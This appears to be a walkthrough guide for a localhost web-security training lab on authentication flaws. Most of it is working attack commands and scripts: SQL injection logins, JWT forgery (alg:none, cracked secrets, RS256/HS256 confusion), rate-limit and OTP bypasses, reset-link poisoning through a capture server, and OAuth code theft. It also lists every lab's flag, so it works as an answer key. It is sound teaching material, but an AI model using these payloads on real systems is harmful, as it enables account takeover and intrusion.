# web-labs — Complete Solving Guide

This is the single reference for solving every lab across both categories —
57 standalone labs (36 auth + 21 rate-limiting) plus 4 boss apps, for a
total of 61. For each lab: scenario, tools, the exact curl/Burp commands
that work, and the expected flag.

**Prerequisites**
- Dashboard running: `cd dashboard && ./run.sh` then start labs from `http://localhost:9999`
  (or run any lab standalone with its own `./run.sh`)
- Burp Suite, proxy set to `127.0.0.1:8080`, for the labs that call for it
- `curl`, `python3` (`hashlib`, `hmac`, `base64`, `json`, `threading` — all stdlib, no installs needed)
- `jwt_tool` and `hashcat` for the JWT secret-cracking labs (optional — the
  Python one-liners in each entry work without them)

**How this guide is organized:** Category → Lab number → Tier (easy → medium
→ hard), followed by that category's boss app(s). Work tiers in order —
each one assumes you understand why the previous tier's fix works and
what's still missing.

**Ports:** every lab runs standalone on its own port (shown per entry) and
is also reachable through the dashboard at `http://localhost:9999`, which
starts/stops it for you.

---

# Category 01 — Authentication (Login/Signup)

12 vulnerability classes × 3 tiers = 36 labs, plus 3 boss apps (SocialConnect, InternalHub, ResetMe).

---

## 1. SQLi Login Bypass

### 1.1 SQLi Login Bypass — Easy

**Port:** `8001`  |  **Flag:** `FLAG{sqli_login_bypass_easy_ok}`

**Scenario:**
Log in to the admin dashboard **without knowing the admin password**.

You'll know you succeeded when the dashboard shows:
`FLAG{sqli_login_bypass_easy_ok}`

**Tools:**
- **Burp Suite** (Proxy + Repeater) — intercept the `POST /login` request, modify the `username`/`password` parameters, and resend. This is the primary intended workflow — set your browser proxy to Burp (127.0.0.1:8080) before starting.
- **curl** — for scripting the bypass once you've confirmed it manually (see below).
- No recon tools needed for this one — it's a single known endpoint. (Later labs in this category will bring in `ffuf`, `assetfinder`, `jwt_tool`, etc.)

**Walkthrough:**

Normal (failing) login:
```bash
curl -i -X POST http://localhost:8001/login \
  -d "username=admin&password=wrongpass"
```

The bypass — save cookies so you can follow the session:
```bash
curl -i -c cookies.txt -X POST http://localhost:8001/login \
  -d "username=admin'--&password=x"

curl -b cookies.txt http://localhost:8001/dashboard
```

---

### 1.2 SQLi Login Bypass — Medium

**Port:** `8002`  |  **Flag:** `FLAG{sqli_login_bypass_medium_ok}`

**Scenario:**
Reach the admin dashboard. Your easy-tier payload (`admin'--`) will now be rejected — the app filters it. Find a way around the filter.

**Tools:**
- **Burp Suite** (Proxy + Repeater) — send the login request to Repeater, you'll be iterating on payloads quickly
- **curl** — once you've found the working payload shape

**Walkthrough:**

```bash
# This will now fail (filtered):
curl -i -X POST http://localhost:8002/login -d "username=admin'--&password=x"

# Bypass shape — vary case, use a block comment instead of --
curl -i -c cookies.txt -X POST http://localhost:8002/login \
  --data-urlencode "username=' or 1=1/*" \
  --data-urlencode "password=x"

curl -b cookies.txt http://localhost:8002/dashboard
```

---

### 1.3 SQLi Login Bypass — Hard

**Port:** `8003`  |  **Flag:** `FLAG{sqli_login_bypass_hard_ok}`

**Scenario:**
Reach the admin dashboard. The main `/login` form is now safe — properly parameterized, no injection possible there. Somewhere else in this app is a different, unsanitized entry point. Find it first, then exploit it.

**Tools:**
- **Burp Suite** — Proxy to capture all traffic while you interact with the page normally, then check history for any requests you didn't expect. Also check the page source / DOM for hidden elements Burp's proxy history won't show you directly.
- **curl** — for scripting once you've identified the endpoint and injection point
- View-source (Ctrl+U) — sometimes the fastest recon tool of all

**Walkthrough:**

```bash
# Confirm main login is safe:
curl -i -X POST http://localhost:8003/login -d "username=admin'--&password=x"

# Found the hidden endpoint (device-login) and its parameter (device_id) —
# try the "obvious" value first:
curl -i -c cookies.txt -X POST http://localhost:8003/device-login -d "device_id=1"
curl -b cookies.txt http://localhost:8003/dashboard
# (this logs in as SOME user — check the role. If it's not admin, you need
#  a technique that doesn't depend on knowing the right ID)

# UNION-based approach — pull the admin row directly by role instead of guessing an ID:
curl -i -c cookies2.txt -X POST http://localhost:8003/device-login \
  --data-urlencode "device_id=0 UNION SELECT id,username,password,role FROM users WHERE role='admin'"
curl -b cookies2.txt http://localhost:8003/dashboard
```

---

## 2. User Enumeration

### 2.1 User Enumeration — Easy

**Port:** `8101`  |  **Flag:** `FLAG{user_enum_easy_ok}`

**Scenario:**
Confirm a valid username on this system, then log into it.

**Tools:**
- **Burp Suite** (Proxy + Intruder) — send a login attempt to Intruder, put a username wordlist in the `username` field, and look for a difference in the response between entries.
- **curl** — for quick manual checks once you've spotted the pattern.

**Walkthrough:**

```bash
curl -s -X POST http://localhost:8101/login -d "username=doesnotexist&password=x"
curl -s -X POST http://localhost:8101/login -d "username=admin&password=x"
# compare the two response bodies

curl -s -X POST http://localhost:8101/login -d "username=admin&password=W1nter-Is-Coming!"
```

---

### 2.2 User Enumeration — Medium

**Port:** `8102`  |  **Flag:** `FLAG{user_enum_medium_ok}`

**Scenario:**
The error message is now the same no matter what you submit. Find another way to confirm a valid username, then log in.

**Tools:**
- **Burp Suite** — Repeater's response-time indicator, or send a batch through Intruder and sort by response time.
- **curl** with `-w "%{time_total}\n"` — simple, reliable way to measure response time from the command line.

**Walkthrough:**

```bash
# Repeat a few times each and compare:
curl -s -o /dev/null -w "%{time_total}\n" -X POST http://localhost:8102/login -d "username=admin&password=wrong"
curl -s -o /dev/null -w "%{time_total}\n" -X POST http://localhost:8102/login -d "username=doesnotexist&password=wrong"

curl -s -X POST http://localhost:8102/login -d "username=admin&password=W1nter-Is-Coming!"
```

---

### 2.3 User Enumeration — Hard

**Port:** `8103`  |  **Flag:** `FLAG{user_enum_hard_ok}`

**Scenario:**
`/login` is fully fixed here — identical message, equalized timing. Don't waste time on it. This app also has a "Forgot password" flow — find the enumeration bug there, confirm the admin's email address, and submit it to `/confirm-email` to get the flag.

**Tools:**
- **Burp Suite Comparer** — send two forgot-password responses (one for a real-looking email, one for a fake one) to Comparer and diff them byte-for-byte. This is exactly the tool built for this kind of bug.
- **curl** with `-w "%{size_download}\n"` — quick command-line equivalent if you don't want to fire up Burp for this one.

**Walkthrough:**

```bash
curl -s -o /dev/null -w "%{size_download}\n" -X POST http://localhost:8103/forgot-password -d "email=admin@corp.local"
curl -s -o /dev/null -w "%{size_download}\n" -X POST http://localhost:8103/forgot-password -d "email=totallyfake@corp.local"
# note the byte difference

curl -s -X POST http://localhost:8103/confirm-email -d "email=admin@corp.local"
```

---

## 3. Brute Force / No Rate Limit

### 3.1 Brute Force / No Rate Limit — Easy

**Port:** `8201`  |  **Flag:** `FLAG{bruteforce_easy_ok}`

**Scenario:**
Brute-force `jdoe`'s password using the provided wordlist.

**Tools:**
- **Burp Suite Intruder** — capture a login attempt, send to Intruder, mark the `password` parameter as the payload position, load `wordlist.txt` as the payload list, attack, then check response lengths/status for the outlier.
- **curl** — for a fast scripted loop, no Burp needed.

**Walkthrough:**

```bash
while read -r pw; do
  echo -n "$pw -> "
  curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:8201/login -d "username=jdoe&password=$pw"
done < wordlist.txt
```

---

### 3.2 Brute Force / No Rate Limit — Medium

**Port:** `8202`  |  **Flag:** `FLAG{bruteforce_medium_ok}`

**Scenario:**
There's a real 5-attempt-per-IP rate limit here now — confirm it triggers, then find a way around it and brute-force `jdoe`'s password.

**Tools:**
- **Burp Suite Intruder** — same Intruder setup as the easy tier, but this time add a second payload position on the `X-Forwarded-For` request header (add the header manually in Repeater first, then send to Intruder) and use a "Numbers" payload type to generate a fresh fake IP per request, running both payload sets simultaneously (Pitchfork mode).
- **curl** — for a scripted loop that rotates a header per request.

**Walkthrough:**

```bash
# Confirm the limit exists (should 429 after 5):
for i in 1 2 3 4 5 6 7; do
  curl -s -o /dev/null -w "attempt $i -> %{http_code}\n" -X POST http://localhost:8202/login -d "username=jdoe&password=wrong$i"
done

# Bypass — rotate X-Forwarded-For on every request:
i=1
while read -r pw; do
  curl -s -X POST http://localhost:8202/login -H "X-Forwarded-For: 10.0.0.$i" -d "username=jdoe&password=$pw"
  i=$((i+1))
done < wordlist.txt
```

---

### 3.3 Brute Force / No Rate Limit — Hard

**Port:** `8203`  |  **Flag:** `FLAG{bruteforce_hard_ok}`

**Scenario:**
`X-Forwarded-For` spoofing no longer works here — confirmed fixed, real IP is used. The rate limit (5 attempts) is otherwise correctly enforced one request at a time. Find a way to defeat it anyway, then brute-force `jdoe`'s password.

**Tools:**
- **Burp Suite Repeater — "Send group in parallel" / single-packet attack** — this is the intended tool. Duplicate the login request 15-20 times in a tab group, set the `password` field to a different wordlist entry per tab, and fire them all at once.
- **Burp Turbo Intruder** (extension) — built specifically for this kind of race-condition testing; has example scripts for exactly this attack pattern.
- Plain sequential `curl` loops or `xargs -P` **will not reliably work** for this one — process-spawn overhead means requests don't actually land close enough together. You need genuinely simultaneous requests (a single script firing them all at once, or Burp's parallel-send feature).

**Walkthrough:**

Sequential curl won't reliably trigger this — but here's the shape of what you're going for (a true parallel burst), for reference:
```bash
# Illustrative only — real exploitation is more reliable via Burp's
# "send group in parallel" than shell-spawned curl processes:
for pw in $(cat wordlist.txt); do
  curl -s -X POST http://localhost:8203/login -d "username=jdoe&password=$pw" &
done
wait
```

---

## 4. Session Fixation

### 4.1 Session Fixation — Easy

**Port:** `8301`  |  **Flag:** `FLAG{session_fixation_easy_ok}`

**Scenario:**
You are the attacker. You don't know the admin's password and never will. Get into their session anyway.

**Tools:**
- **Burp Suite** — visit `/login`, check the `Set-Cookie` response for `sessionId` in Proxy history. Notice the server accepts whatever value you send back, even one it didn't generate.
- **curl** with `-b` (send a chosen cookie) and `-c` (save cookies) — the simplest way to demonstrate this end-to-end.

**Walkthrough:**

```bash
# 1. Attacker picks a session ID
curl -s -b "sessionId=attacker-chosen-id-123" http://localhost:8301/login -o /dev/null

# 2. "Victim" uses that same ID and logs in for real (you don't see their password)
curl -s -b "sessionId=attacker-chosen-id-123" -X POST http://localhost:8301/victim-logs-in

# 3. Attacker checks the dashboard using the same fixed ID
curl -s -b "sessionId=attacker-chosen-id-123" http://localhost:8301/dashboard
```

---

### 4.2 Session Fixation — Medium

**Port:** `8302`  |  **Flag:** `FLAG{session_fixation_medium_ok}`

**Scenario:**
The server does issue a new `sessionId` on login now. Prove the old, attacker-fixed one still works anyway.

**Tools:**
- **Burp Suite** — watch the `Set-Cookie` header on the `/victim-logs-in` response; you'll see a genuinely different value. The interesting test is whether the *old* cookie from before that response still authenticates.
- **curl** — hold onto your original cookie value manually (don't let curl auto-update it) and test it after "login."

**Walkthrough:**

```bash
curl -s -b "sessionId=attacker-fixed-456" http://localhost:8302/login -o /dev/null
curl -s -b "sessionId=attacker-fixed-456" -X POST http://localhost:8302/victim-logs-in
# note: response mentions a NEW session ID — ignore it, keep using the original:
curl -s -b "sessionId=attacker-fixed-456" http://localhost:8302/dashboard
```

---

### 4.3 Session Fixation — Hard

**Port:** `8303`  |  **Flag:** `FLAG{session_fixation_hard_ok}`

**Scenario:**
The standard login form is properly fixed — confirm that first. This app also has a magic-link (passwordless) login. Find it and prove it reintroduces the bug.

**Tools:**
- **Burp Suite** — check `Set-Cookie` behavior across both flows (`/victim-logs-in` vs. the magic-link endpoint) and compare.
- **curl** — same fixation methodology as the earlier tiers, just pointed at a different endpoint.

**Walkthrough:**

```bash
# Confirm the FIX works on the main flow:
curl -s -b "sessionId=my-fixed-id-789" http://localhost:8303/login -o /dev/null
curl -s -b "sessionId=my-fixed-id-789" -X POST http://localhost:8303/victim-logs-in
curl -s -b "sessionId=my-fixed-id-789" http://localhost:8303/dashboard   # should now fail

# Now try the magic-link flow with a fixed session:
curl -s -b "sessionId=attacker-magic-fixed-999" "http://localhost:8303/magic-login?token=demo-magic-token-abc123"
curl -s -b "sessionId=attacker-magic-fixed-999" http://localhost:8303/dashboard
```

---

## 5. JWT Vulnerabilities

### 5.1 JWT Vulnerabilities — Easy

**Port:** `8401`  |  **Flag:** `FLAG{jwt_alg_none_easy_ok}`

**Scenario:**
Log in as `jdoe` (role: `user`), then forge a token claiming `role: admin` to access `/admin`.

**Tools:**
- **Burp Suite** — the "JWT Editor" extension (BApp Store) can decode, edit, and re-encode JWTs, including switching `alg` to `none` and stripping the signature, all in Repeater.
- **jwt.io** (or `jwt_tool` on Kali) — decode your real token, inspect the header/payload structure.
- **curl** / **Python** — for scripting the forged token once you understand the structure (a JWT is just three base64url segments joined by dots — no special tool is strictly required).

**Walkthrough:**

```bash
# A JWT with alg:none is just: base64url(header) + "." + base64url(payload) + "."
# (trailing dot, empty signature)

python3 -c "
import base64, json
def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
print(b64url({'alg':'none','typ':'JWT'}) + '.' + b64url({'username':'jdoe','role':'admin'}) + '.')
"

curl http://localhost:8401/admin -H "Authorization: Bearer <paste the forged token here>"
```

---

### 5.2 JWT Vulnerabilities — Medium

**Port:** `8402`  |  **Flag:** `FLAG{jwt_weak_secret_medium_ok}`

**Scenario:**
`alg:none` no longer works — confirm that first. Crack the signing secret, then forge an admin token.

**Tools:**
- **hashcat** — `hashcat -m 16500 token.txt secret-wordlist.txt` (mode 16500 is JWT HS256). This is the real tool for this job.
- **jwt_tool** (`python3 jwt_tool.py <token> -C -d secret-wordlist.txt`) — purpose-built for exactly this attack, also handles forging the new token for you.
- **Burp Suite JWT Editor extension** — has a built-in secret-brute-force feature against a wordlist.

**Walkthrough:**

```bash
# 1. Get a real token, note the three dot-separated parts.

# 2. Crack the secret offline (Python shown here; hashcat/jwt_tool do this too):
python3 -c "
import hmac, hashlib, base64
token = '<paste your token>'
h, p, s = token.split('.')
signing_input = f'{h}.{p}'.encode()
target = base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
for word in open('secret-wordlist.txt'):
    word = word.strip()
    if hmac.new(word.encode(), signing_input, hashlib.sha256).digest() == target:
        print('SECRET:', word)
"

# 3. Forge a new token with role:admin, signed with the cracked secret:
python3 -c "
import hmac, hashlib, base64, json
def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
secret = '<cracked secret>'
signing_input = b64url({'alg':'HS256','typ':'JWT'}) + '.' + b64url({'username':'jdoe','role':'admin'})
sig = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
print(signing_input + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"

curl http://localhost:8402/admin -H "Authorization: Bearer <forged token>"
```

---

### 5.3 JWT Vulnerabilities — Hard

**Port:** `8403`  |  **Flag:** `FLAG{jwt_algorithm_confusion_hard_ok}`

**Scenario:**
Tokens here are signed with RS256 using a real 2048-bit RSA key — no weak secret to crack, no `alg:none` shortcut. The server's public key is intentionally exposed (that part is normal and expected for RS256). Use it to forge an admin token anyway.

**Tools:**
- **Burp Suite JWT Editor extension** — has a dedicated "Copy public key as PEM" + "Sign" workflow with a one-click option specifically for the RS256-to-HS256 confusion attack (it lets you pick a JWK/PEM and choose the algorithm to sign with, mismatched on purpose).
- **jwt_tool** — `python3 jwt_tool.py <token> -X k -pk public-key.pem` performs exactly this attack automatically.
- **Python (`hmac`/`hashlib`)** or **Node (`crypto`)** — for understanding and scripting the forge manually, which is worth doing at least once before relying on the automated tools.

**Walkthrough:**

```bash
curl -s http://localhost:8403/public-key.pem -o pubkey.pem

python3 -c "
import hmac, hashlib, base64, json

def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

with open('pubkey.pem', 'rb') as f:
    pubkey_pem = f.read()

signing_input = f\"{b64url({'alg':'HS256','typ':'JWT'})}.{b64url({'username':'jdoe','role':'admin'})}\".encode()
sig = hmac.new(pubkey_pem, signing_input, hashlib.sha256).digest()
print(signing_input.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"

curl http://localhost:8403/admin -H "Authorization: Bearer <forged token>"
```

---

## 6. 2FA / OTP Bypass

### 6.1 2FA / OTP Bypass — Easy

**Port:** `8501`  |  **Flag:** `FLAG{otp_bypass_easy_ok}`

**Scenario:**
Reach the dashboard without ever submitting a correct OTP.

**Tools:**
- **Burp Suite** — Proxy through the full flow once normally, then look at what `/complete-login` actually receives. Repeater is enough to test sending it directly with a forged value.
- **curl** — fastest way to prove this one; you don't even need to interact with the OTP form at all.

**Walkthrough:**

```bash
# You don't even need to log in first — this endpoint doesn't check anything else:
curl -X POST http://localhost:8501/complete-login -d "username=jdoe&otpVerified=true"
```

---

### 6.2 2FA / OTP Bypass — Medium

**Port:** `8502`  |  **Flag:** `FLAG{otp_bypass_medium_ok}`

**Scenario:**
Log in as `jdoe` by brute-forcing the 2FA code — you'll need to resend to keep your attempt budget alive.

**Tools:**
- **Burp Suite Intruder with a macro** — the real tool for this: configure a macro that calls `/resend-otp` every 3 requests, so Intruder's normal "Sniper" sweep through 00-99 never actually hits the lockout.
- **curl / a small script** — for understanding and proving the technique manually first (see below) before reaching for Burp's macro feature.

**Walkthrough:**

```bash
# Log in first (via browser or curl) to establish a pending OTP for jdoe, then:

python3 -c "
import subprocess
username = 'jdoe'
n = 0
for cycle in range(40):
    subprocess.run(['curl','-s','-X','POST','http://localhost:8502/resend-otp','-d',f'username={username}'])
    for g in range(3):
        code = str((cycle*3+g) % 100).zfill(2)
        n += 1
        r = subprocess.run(['curl','-s','-X','POST','http://localhost:8502/verify-otp','-d',f'username={username}&otp={code}'], capture_output=True, text=True)
        if 'FLAG' in r.stdout:
            print(f'SUCCESS after {n} guesses, code={code}')
            print(r.stdout)
            exit()
"
```

---

### 6.3 2FA / OTP Bypass — Hard

**Port:** `8503`  |  **Flag:** `FLAG{otp_bypass_hard_ok}`

**Scenario:**
This is a passwordless "login with code" flow. Known usernames: `jdoe`, `admin`. You can request a code for `jdoe` (your own account) freely. Use that legitimately-obtained code to authenticate as `admin` instead.

**Tools:**
- **Burp Suite Repeater** — request a code for `jdoe`, check the server console (or your own "device") for the value, then edit the verify request's `username` field before sending.
- **curl** — the whole chain is two simple POST requests.

**Walkthrough:**

```bash
curl -X POST http://localhost:8503/request-login-code -d "username=jdoe"
# check server console (or tail -f its log) for the code it "sent" you

curl -X POST http://localhost:8503/verify-login-code -d "username=admin&code=<the code you just got for jdoe>"
```

---

## 7. Password Reset

### 7.1 Password Reset — Easy

**Port:** `8601`  |  **Flag:** `FLAG{password_reset_easy_ok}`

**Scenario:**
Reset `admin`'s password without ever seeing (or needing) the actual reset email.

**Tools:**
- **curl** / **Python** — this one is purely computational, no interception needed.
- **Burp Suite** — trigger a reset for a throwaway/known account first and compare the token you receive against what you'd compute, to confirm the pattern before attacking `admin` blind.

**Walkthrough:**

```bash
python3 -c "import hashlib; print(hashlib.md5('admin'.encode()).hexdigest())"

curl -X POST http://localhost:8601/reset-password \
  -d "username=admin&token=<computed token>&newPassword=hacked123"
```

---

### 7.2 Password Reset — Medium

**Port:** `8602`  |  **Flag:** `FLAG{password_reset_medium_ok}`

**Scenario:**
The reset token is now unguessable (32 random bytes). Instead of attacking the token, attack the *link* that gets emailed to `admin` — make it point at a domain you control, capture the token when the email is "clicked," then use it for real.

**Tools:**
- **Burp Suite Repeater** — intercept the `POST /forgot-password` request and add/modify the `Host` header directly (Repeater lets you edit it even though browsers normally control it).
- **The included `capture-server.py`** — stands in for your own domain/Burp Collaborator to catch the leaked token when the poisoned link is "visited."
- **curl** — `-H "Host: ..."` lets you override the Host header trivially for testing.

**Walkthrough:**

```bash
# Terminal 1:
python3 capture-server.py 9000

# Terminal 2 — poison the link:
curl -X POST http://localhost:8602/forgot-password -H "Host: localhost:9000" -d "username=admin"
# check server console for the "email" — the link now points at localhost:9000

# Simulate the victim clicking it:
curl "http://localhost:9000/reset-password?token=<token from the email>"
# capture-server.py's terminal now shows the captured token

# Use the captured token for real:
curl -X POST http://localhost:8602/reset-password -d "token=<captured token>&newPassword=hacked456"
```

---

### 7.3 Password Reset — Hard

**Port:** `8603`  |  **Flag:** `FLAG{password_reset_hard_ok}`

**Scenario:**
Sending a malicious `Host` header directly no longer works — confirm that first. Find the header that still lets you poison the link anyway.

**Tools:**
- **Burp Suite Repeater** — add a `X-Forwarded-Host` header manually (it's not sent by browsers by default) alongside a legitimate `Host` header, and compare behavior.
- **capture-server.py** — same as medium tier, catches the leaked token.
- **curl** with two `-H` flags — cleanest way to test this precisely.

**Walkthrough:**

```bash
# Terminal 1:
python3 capture-server.py 9001

# Terminal 2 — Host is legit, X-Forwarded-Host is the attack:
curl -X POST http://localhost:8603/forgot-password \
  -H "Host: localhost:8603" \
  -H "X-Forwarded-Host: localhost:9001" \
  -d "username=admin"

# check server console — the link points at localhost:9001 despite the legit Host

curl "http://localhost:9001/reset-password?token=<token from the email>"
# capture-server.py's terminal shows the captured token

curl -X POST http://localhost:8603/reset-password -d "token=<captured token>&newPassword=hacked789"
```

---

## 8. Mass Assignment

### 8.1 Mass Assignment — Easy

**Port:** `8701`  |  **Flag:** `FLAG{mass_assignment_easy_ok}`

**Scenario:**
Sign up with an admin role, even though the signup form only exposes username/password fields.

**Tools:**
- **Burp Suite Repeater** — capture the signup request the form actually sends, then add a field to the JSON body that the UI never exposed.
- **curl** — quickest way to test this directly.

**Walkthrough:**

```bash
curl -X POST http://localhost:8701/api/signup \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"x","role":"admin"}'

curl "http://localhost:8701/admin?username=attacker"
```

---

### 8.2 Mass Assignment — Medium

**Port:** `8702`  |  **Flag:** `FLAG{mass_assignment_medium_ok}`

**Scenario:**
`"role":"admin"` is blocked now — confirm that. Find the other field that also grants access.

**Tools:**
- **Burp Suite Intruder** — put the field NAME itself in the payload position and sweep a small wordlist of common privilege-flag names (`role`, `isAdmin`, `admin`, `is_admin`, `isSuperUser`, `accessLevel`, `permissions`) against the signup endpoint, checking `/admin` after each.
- **curl** — for testing candidates one at a time once you have a shortlist.

**Walkthrough:**

```bash
# Confirm role is blocked:
curl -X POST http://localhost:8702/api/signup -H "Content-Type: application/json" \
  -d '{"username":"a","password":"x","role":"admin"}'
curl "http://localhost:8702/admin?username=a"   # still forbidden

# Try the sibling field:
curl -X POST http://localhost:8702/api/signup -H "Content-Type: application/json" \
  -d '{"username":"b","password":"x","isAdmin":true}'
curl "http://localhost:8702/admin?username=b"
```

---

### 8.3 Mass Assignment — Hard

**Port:** `8703`  |  **Flag:** `FLAG{mass_assignment_hard_ok}`

**Scenario:**
Both earlier bugs are genuinely fixed: `role` is validated against an allowlist (`user`/`guest` only), and the `isAdmin` field from the medium tier no longer exists in this app at all. Find a way to become admin anyway by sending the `role` parameter more than once in the same request.

**Tools:**
- **Burp Suite Repeater** — send the signup request with `role` included twice in the body, in different orders, and compare results.
- **curl** — form-urlencoded bodies make duplicate parameters trivial to send: just repeat `role=...` twice in the `-d` string.

**Walkthrough:**

```bash
# Single admin role — rejected:
curl -X POST http://localhost:8703/api/signup -d "username=a&password=x&role=admin"

# Duplicate parameter — safe value first, real payload second:
curl -X POST http://localhost:8703/api/signup -d "username=b&password=x&role=user&role=admin"
curl "http://localhost:8703/admin?username=b"
```

---

## 9. OAuth CSRF

### 9.1 OAuth CSRF — Easy

**Port:** `8801`  |  **Flag:** `FLAG{oauth_csrf_easy_ok}`

**Scenario:**
Get a completely fresh session (that never called `/login/google` itself) logged in as `attacker@evil.com`, purely by visiting a crafted URL.

**Tools:**
- **Burp Suite** — two browser profiles (or Incognito + normal window) with separate cookie jars is the realistic equivalent of what's shown here in curl.
- **curl** with `-c`/`-b` — cleanest way to demonstrate two distinct sessions.

**Walkthrough:**

```bash
# Trace the attacker's own flow, capture the final callback URL without visiting it as the attacker:
curl -s -i "http://localhost:8801/login/google?identity=attacker@evil.com" | grep -i location
# follow that Location manually one more hop to get the final /oauth/callback?code=... URL

# A totally separate session visits that URL:
curl -s -c victim_cookies.txt "http://localhost:8801/oauth/callback?code=<captured code>"
curl -s -b victim_cookies.txt http://localhost:8801/dashboard
```

---

### 9.2 OAuth CSRF — Medium

**Port:** `8802`  |  **Flag:** `FLAG{oauth_csrf_medium_ok}`

**Scenario:**
Same goal as the easy tier — get a fresh session logged in as `attacker@evil.com` without it ever starting its own login flow. This time there's a `state` parameter in play; you'll need to understand what it's actually validating (and what it isn't) to get past it.

**Tools:**
- **Burp Suite** — two browser profiles again; watch that a `state` value now appears throughout the flow and gets checked, but notice what session it's (or isn't) tied to.
- **curl** with `-c`/`-b` — same two-cookie-jar methodology as the easy tier.

**Walkthrough:**

```bash
curl -s -i "http://localhost:8802/login/google?identity=attacker@evil.com" | grep -i location
# follow one more hop to get the full /oauth/callback?code=...&state=... URL

curl -s -c victim_cookies.txt "http://localhost:8802/oauth/callback?code=<code>&state=<state>"
curl -s -b victim_cookies.txt http://localhost:8802/dashboard
```

---

### 9.3 OAuth CSRF — Hard

**Port:** `8803`  |  **Flag:** `FLAG{oauth_csrf_hard_ok}`

**Scenario:**
The state fix from the medium tier holds — confirm that first. This app also lets `/login/google` accept a `redirect_uri` override (a "send me back here after login" convenience feature). Use it to leak a real victim's authorization code to your own server, then use it to log in as them.

**Tools:**
- **Burp Suite** — build the malicious `/login/google?redirect_uri=...` link in Repeater, then simulate the "victim" completing it in a second browser profile.
- **capture-server.py** — catches the leaked authorization code.
- **curl** with two cookie jars — one for the "victim" completing a real login through your malicious link, one for the attacker's own separate session.

**Walkthrough:**

```bash
# Terminal 1:
python3 capture-server.py 9003

# "Victim" (own cookie jar) clicks the malicious link — redirect_uri points at your capture server:
curl -s -i -c victim.txt \
  "http://localhost:8803/login/google?identity=victim@company.com&redirect_uri=http%3A%2F%2Flocalhost%3A9003%2Fcapture%3Ftrusted%3Dlocalhost%3A8803" \
  | grep -i location
# follow one more hop with -b/-c victim.txt — the final redirect lands on YOUR capture server with the code attached
# capture-server.py's terminal now shows the leaked code

# Attacker gets their own valid state (don't need to finish this flow):
curl -s -i -c attacker.txt "http://localhost:8803/login/google?identity=attacker@evil.com" | grep -i location
# extract the "state=" value from that Location header

# Redeem the victim's leaked code under your own valid state:
curl -s -b attacker.txt -c attacker.txt \
  "http://localhost:8803/oauth/callback?code=<victim's leaked code>&state=<your own state>"

curl -s -b attacker.txt http://localhost:8803/dashboard
```

---

## 10. Open Redirect

### 10.1 Open Redirect — Easy

**Port:** `8901`  |  **Flag:** `FLAG{open_redirect_easy_ok}`

**Scenario:**
Get `/login` to redirect you to an entirely different server (an "external site" companion script is included) instead of anywhere within this app.

**Tools:**
- **Burp Suite Repeater** — capture the login POST, change the hidden `next` field, resend, check the `Location` response header.
- **curl** — `-i` shows you the `Location` header directly without needing to follow it.

**Walkthrough:**

```bash
curl -i -X POST http://localhost:8901/login -d "username=jdoe&password=letmein&next=http://localhost:9501/"
# check the Location header — it's exactly what you sent
```

---

### 10.2 Open Redirect — Medium

**Port:** `8902`  |  **Flag:** `FLAG{open_redirect_medium_ok}`

**Scenario:**
A direct absolute URL (`http://...`) is rejected now. Get redirected off-app anyway.

**Tools:**
- **Burp Suite Repeater** — try a few variations of the `next` value and watch the `Location` header each time.
- **curl** — `--data-urlencode` matters here since `//` needs to survive URL-encoding correctly in a form body.

**Walkthrough:**

```bash
curl -i -X POST http://localhost:8902/login \
  --data-urlencode "next=//localhost:9502/" \
  -d "username=jdoe&password=letmein"
# Location: //localhost:9502/  — a real browser treats this as absolute
```

---

### 10.3 Open Redirect — Hard

**Port:** `8903`  |  **Flag:** `FLAG{open_redirect_hard_ok}`

**Scenario:**
The protocol-relative trick is fixed. This version allows absolute URLs, but only ones starting with the trusted app's own domain string (`http://trusted-app.local`). Get redirected to the external site anyway.

**Tools:**
- **Burp Suite Repeater** — craft the `next` value manually; Repeater won't "helpfully" re-encode or reject unusual URL syntax the way a browser address bar might.
- **curl** with `-L` — actually follow the redirect to prove where it really connects, not just what the `Location` header says.

**Walkthrough:**

```bash
curl -i -X POST http://localhost:8903/login \
  --data-urlencode "next=http://trusted-app.local@localhost:9503/" \
  -d "username=jdoe&password=letmein"
# Location header shows the full crafted URL — now prove where it ACTUALLY goes:

curl -L "http://trusted-app.local@localhost:9503/"
# curl (like a real browser) connects to localhost:9503 — "trusted-app.local" was never a host at all
```

---

## 11. Account Takeover (Email)

### 11.1 Account Takeover (Email) — Easy

**Port:** `9001`  |  **Flag:** `FLAG{identity_injection_easy_ok}`

**Scenario:**
Authenticate as yourself, then claim to be `victim@company.com` when completing login.

**Tools:**
- **Burp Suite Repeater** — go through the flow once normally, capture the `/complete-login` POST, then edit the `email` field and resend.
- **curl** — the whole chain is two simple requests.

**Walkthrough:**

```bash
# Authenticate as yourself, capture your real token from the redirect:
curl -s -i "http://localhost:9001/oauth/authorize?identity=attacker@evil.com" | grep -i location

# Complete login, but lie about the email:
curl -c cookies.txt -X POST http://localhost:9001/complete-login \
  -d "access_token=<your real token>&email=victim@company.com"

curl -b cookies.txt http://localhost:9001/dashboard
```

---

### 11.2 Account Takeover (Email) — Medium

**Port:** `9002`  |  **Flag:** `FLAG{preemptive_takeover_medium_ok}`

**Scenario:**
Pre-create an account using `victim@company.com`, then simulate the victim signing in via Google with that same email. Prove both paths reach the same account.

**Tools:**
- **Burp Suite** — not strictly necessary here; this is more about understanding the account-linking logic than intercepting traffic. Two browser sessions (or one + curl) demonstrate it cleanly.
- **curl** — sign up, then hit the OAuth login endpoint, then check the dashboard.

**Walkthrough:**

```bash
# Attacker pre-creates the account:
curl -X POST http://localhost:9002/signup -d "email=victim@company.com&password=attackerpassword123"

# "Victim" later does a real Google login with the same email:
curl -c victim.txt "http://localhost:9002/oauth/login?identity=victim@company.com"
curl -b victim.txt http://localhost:9002/dashboard

# Attacker's original password still works on the same account:
curl -c attacker.txt -X POST http://localhost:9002/login -d "email=victim@company.com&password=attackerpassword123"
curl -b attacker.txt http://localhost:9002/dashboard
```

---

### 11.3 Account Takeover (Email) — Hard

**Port:** `9003`  |  **Flag:** `FLAG{csrf_email_change_hard_ok}`

